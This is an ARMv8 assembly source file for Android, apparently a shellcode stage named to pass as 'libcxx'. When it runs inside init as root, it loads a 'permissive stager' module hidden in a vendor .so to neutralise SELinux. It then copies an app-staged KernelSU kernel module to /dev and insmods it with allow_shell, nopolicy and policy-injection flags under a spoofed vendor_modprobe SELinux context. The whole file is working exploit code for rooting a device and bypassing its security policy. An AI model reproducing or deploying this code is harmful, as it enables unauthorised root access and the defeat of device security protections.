    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data


libcxx_data:

mutex_file:
    .asciz "/dev/df"
exe_path:
    .asciz "/vendor/bin/insmod"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
ko_src:
    .asciz "/data/user_de/0/df.root/kko"
ko_dst:
    .asciz "/dev/k.ko"
mk_s0:
    .asciz "/dev/dfs0"
mk_s1:
    .asciz "/dev/dfs1"
mk_se:
    .asciz "/dev/dfsE"
mk_so:
    .asciz "/dev/dfsO"
mk_sw:
    .asciz "/dev/dfsW"
mk_c1:
    .asciz "/dev/dfc1"
mk_c2:
    .asciz "/dev/dfc2"
mk_c3:
    .asciz "/dev/dfc3"
mk_cd:
    .asciz "/dev/dfcD"
mk_r0:
    .asciz "/dev/dfr0"
mk_r1:
    .asciz "/dev/dfr1"
mk_m0:
    .asciz "/dev/dfm0"
p_nokprobe:
    .asciz "nokprobe=1"
p_allow_shell:
    .asciz "allow_shell=1"
p_nopolicy:
    .asciz "nopolicy=1"
p_dpolicy:
    .asciz "dpolicy_inject=1"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
ko_target_end:
    .skip 32, 0                             /* pad to 64 bytes - app writes here */

    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    stp x19, x20, [sp, #-16]!

    // root uid = 0, init tid = 1
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // one-shot mutex (/dev is devtmpfs, wiped each boot; never unlink
    // stale markers - re-arming causes an insmod storm -> hardlockup)
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, return

    sub     sp, sp, 16
    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    mov     w9, #200
hk_retry:
    mov     x8, SYS_clone
    add     x4, sp, 8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    cmp     w0, #0
    bge     hk_ok
    sub     w9, w9, #1
    cbnz    w9, hk_retry
    mov     x0, -100
    adr     x1, mutex_file
    mov     x2, xzr
    mov     x8, #35
    svc     0
    b       return
hk_ok:
    str     w0, [sp, 8]
    add     sp, sp, 16
    cbnz    w0, return

    // ── worker child ──────────────────────────────────────────────────────
    // frame: argvA @0, argvB @32, copy buffer @128 (1024B)
    sub     sp, sp, 1152

    // ── step 1: carrier insmod (the app wrote the permissive stager into
    // the vendor .so carrier; insmod it first so all later SELinux checks
    // are neutralized - incl. this worker reading the app data dir)
    adr     x1, exe_path
    str     x1, [sp, 0]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    mov     x0, sp
    bl      fork_insmod
    adr     x1, mk_s0
    cbz     w0, 1f
    cmp     w0, #127
    adr     x1, mk_se
    b.eq    1f
    cmp     w0, #126
    adr     x1, mk_so
    b.eq    1f
    cmp     w0, #125
    adr     x1, mk_sw
    b.eq    1f
    adr     x1, mk_s1
1:  mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

    // ── step 2: copy the app-staged KernelSU .ko to /dev/k.ko
    // (init-domain worker, uid 0; SELinux permissive after step 1)
    mov     x0, -100
    adr     x1, ko_src
    mov     x2, xzr
    mov     x8, #SYS_openat
    svc     0
    cmp     w0, #0
    b.ge    3f
    adr     x1, mk_c1
    b       9f
3:  mov     x19, x0
    mov     x0, -100
    adr     x1, ko_dst
    movl    x2, (O_WRONLY|O_CREAT|O_TRUNC|O_CLOEXEC)
    mov     x3, #0644
    mov     x8, #SYS_openat
    svc     0
    cmp     w0, #0
    b.ge    4f
    adr     x1, mk_c2
    b       9f
4:  mov     x20, x0
cp_loop:
    mov     x0, x19
    add     x1, sp, #128
    mov     x2, #1024
    mov     x8, #SYS_read
    svc     0
    cmp     x0, #0
    b.le    cp_done
    mov     x23, x0
    mov     x0, x20
    add     x1, sp, #128
    mov     x2, x23
    mov     x8, #SYS_write
    svc     0
    b       cp_loop
cp_done:
    mov     x0, x19
    mov     x8, #SYS_close
    svc     0
    mov     x0, x20
    mov     x8, #SYS_close
    svc     0
    adr     x1, mk_cd
9:  mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

    // ── step 3: insmod /dev/k.ko with the flag set
    adr     x1, exe_path
    str     x1, [sp, 32]
    adr     x1, ko_dst
    str     x1, [sp, 40]
    adr     x1, p_nokprobe
    str     x1, [sp, 48]
    adr     x1, p_allow_shell
    str     x1, [sp, 56]
    adr     x1, p_nopolicy
    str     x1, [sp, 64]
    adr     x1, p_dpolicy
    str     x1, [sp, 72]
    str     xzr, [sp, 80]
    add     x0, sp, #32
    bl      fork_insmod
    adr     x1, mk_r0
    cbz     w0, 2f
    adr     x1, mk_r1
2:  mov     x0, -100
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

    // stage done marker
    mov     x0, -100
    adr     x1, mk_m0
    movl    x2, (O_WRONLY|O_CREAT|O_CLOEXEC)
    mov     x3, #0420
    mov     x8, #SYS_openat
    svc     0

worker_cleanup:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

    // ── fork_insmod: x0 = argv → w0 = exit code (child sides never return)
fork_insmod:
    stp     x29, x30, [sp, #-48]!
    str     x19, [sp, #16]
    mov     x19, x0
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbz     w0, fi_child
    blt     fi_fail
    add     x1, sp, #24
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_wait4
    svc     0
    ldr     w0, [sp, 24]
    lsr     w0, w0, #8
    and     w0, w0, #0xff
    b       fi_out
fi_fail:
    mov     x0, #255
fi_out:
    ldr     x19, [sp, #16]
    ldp     x29, x30, [sp], #48
    ret
fi_child:
    // attr/exec = vendor_modprobe (load-bearing domain for insmod), then
    // execve. No console-fd close/flush (may stall on the dead PL011).
    mov     x0, -100
    adr     x1, attr_exec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    cmp     w0, #0
    b.lt    fi_e_open
    mov     x20, x0
    adr     x1, selinux_ctx
    mov     x2, selinux_ctx_end - selinux_ctx
    mov     x8, #SYS_write
    svc     0
    cmp     x0, #23
    b.ne    fi_e_write
    ldr     x0, [x19]           // argv[0] = path
    mov     x1, x19             // argv array
    mov     x2, xzr             // envp
    mov     x8, #SYS_execve
    svc     0
    mov     x0, #127
    b       fi_exit
fi_e_open:
    mov     x0, #126
    b       fi_exit
fi_e_write:
    mov     x0, #125
fi_exit:
    mov     x8, #94
    svc     0

return:
    ldp x19, x20, [sp], #16
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
